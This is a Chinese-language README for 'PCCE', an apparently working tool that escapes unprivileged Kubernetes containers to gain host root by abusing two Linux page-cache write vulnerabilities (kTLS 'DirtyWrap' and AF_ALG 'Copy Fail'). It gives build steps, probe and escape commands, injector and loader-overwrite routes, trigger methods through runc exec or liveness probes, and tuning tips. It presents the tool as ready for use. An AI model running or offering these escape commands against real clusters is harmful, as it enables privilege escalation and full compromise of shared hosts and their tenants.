# PCCE — Page Cache Container Escape

利用 Linux page cache 写漏洞，从普通容器逃逸并在宿主机以 root 执行命令。只修改内存 page cache，不修改磁盘文件。

支持两种写原语：

- **DirtyWrap**（CVE-2026-145930，kTLS）
- **Copy Fail**（CVE-2026-31431，AF_ALG）

## 构建

```bash
make
make verify
```

需要 `gcc`/`ld`（或交叉工具链）和 Go 1.22+。

## 使用

### 1. 探测

```bash
# 查看写原语
pcce primitive list
pcce primitive probe auto

# 检查逃逸可行性
pcce preflight --mode exec
pcce preflight --mode restart
```

### 2. 执行逃逸

```bash
# 先看计划，不修改任何 page cache
pcce escape exec --dry-run --cmd 'id > /tmp/pwned'

# exec 模式
pcce escape exec --cmd 'id > /tmp/pwned'

# restart 模式
pcce escape restart --cmd 'id > /tmp/pwned'
```

`exec` 模式需要外部触发一次 runc exec：Pod 配置 `livenessProbe: exec`，或手动执行：

```bash
kubectl exec <pod> -- /bin/sh -c true
```

`restart` 模式会先调度停止容器并等待 kubelet 重启，不需要外部触发。

### 常用参数

| 参数 | 说明 |
|---|---|
| `--cmd, -c` | 宿主机 root 要执行的命令 |
| `--primitive` | `auto`（默认，先 Copy Fail 后 DirtyWrap）、`copyfail`、`dirtywrap` |
| `--target, -t` | exec 模式覆盖的目标，默认 `/bin/sh` |
| `--timeout` | exec 等待触发的时间；restart 等待容器退出的时间 |
| `--no-restore` | 不自动执行 `drop_caches` 恢复 page cache |
| `--via-linker` | 强制使用 loader-assisted exec 路线 |
| `--dry-run` | 只输出计划 |
| `-o, --output` | `text`（默认）、`json`、`yaml` |
| `--color` | `always`（默认，彩色 + emoji 图标）、`auto`、`never`；`json`/`yaml` 输出始终无颜色 |
| `-v` | 输出详细诊断 |

示例：

```bash
pcce escape exec --primitive dirtywrap --cmd 'id > /tmp/pwned' --timeout 60s
pcce escape restart --cmd 'id > /tmp/pwned'
pcce preflight --mode restart -o json
```

兼容旧命令：

```bash
pcce exec --cmd 'id > /tmp/pwned'
pcce restart --cmd 'id > /tmp/pwned'
pcce restart --preflight
```

其它命令：`pcce version`、`pcce injector verify`、`pcce plugin list`。外部 `pcce-<name>` 可执行文件可通过 `pcce <name>` 调用。

## 自动路线选择

- 容器有可用 glibc 动态链接器：exec 直接捕获 runc；restart 走正常重启链
- 容器没有动态链接器路径（Alpine/musl/distroless）：
  - 工具自动创建运行时 placeholder `/lib64/ld-linux-x86-64.so.2`
  - exec 自动走 loader-assisted 路线：写 injector 到 placeholder page cache，覆写目标 shebang，触发时由动态 runc 加载 injector
  - restart 如果发现 placeholder 位于临时 rootfs、重启后会丢失，会自动改走不重启容器的 exec 路线
- 路径不可写（例如非 root 且根文件系统只读）时，preflight 会提醒环境限制

## 注意事项

- DirtyWrap 需要内核存在 CVE-2026-145930 且 `tls` 模块可用
- Copy Fail 需要内核存在 CVE-2026-31431 且 AF_ALG `authencesn` 可用
- restart 需要宿主机 runc 动态链接；静态 runc 请用 exec 模式
- 旧内核（< 6.5）DirtyWrap 走 race 路径较慢；如果必须通过 page cache 写 injector（例如覆写镜像自带的只读 ld.so）会耗时较长（DirtyWrap 变体约 5.4KB，已按原语拆分并裁剪 ELF 头）。新建的可写 placeholder 会直接用普通 write 写入 injector，不需要走 race 路径，速度很快
- loader-assisted 路线请用手动 `kubectl exec` 触发，或给 `livenessProbe exec` 设置 `timeoutSeconds >= 30`；默认 1 秒超时可能打断 injector 写入
- `--cmd` 生成的 payload 上限约 1KB；超长命令请写成脚本后在 `--cmd` 中调用该脚本
- 容器不需要 privileged、hostPID、hostNetwork 或额外 capabilities

## CI 与 Release

- 推送到任意分支或创建 PR：GitHub Actions 自动构建 injector、`pcce`、校验产物并运行全部单元测试
- 推送 `v*` tag：自动构建并发布 GitHub Release，产物包含：
  - `pcce-linux-amd64`
  - `pcce-linux-amd64.tar.gz`
  - `sha256sums.txt`

手动触发发布：

```bash
git tag v0.1.0
git push origin v0.1.0
```

## 恢复

payload 默认自动执行恢复。手动恢复：

```bash
echo 3 > /proc/sys/vm/drop_caches
```
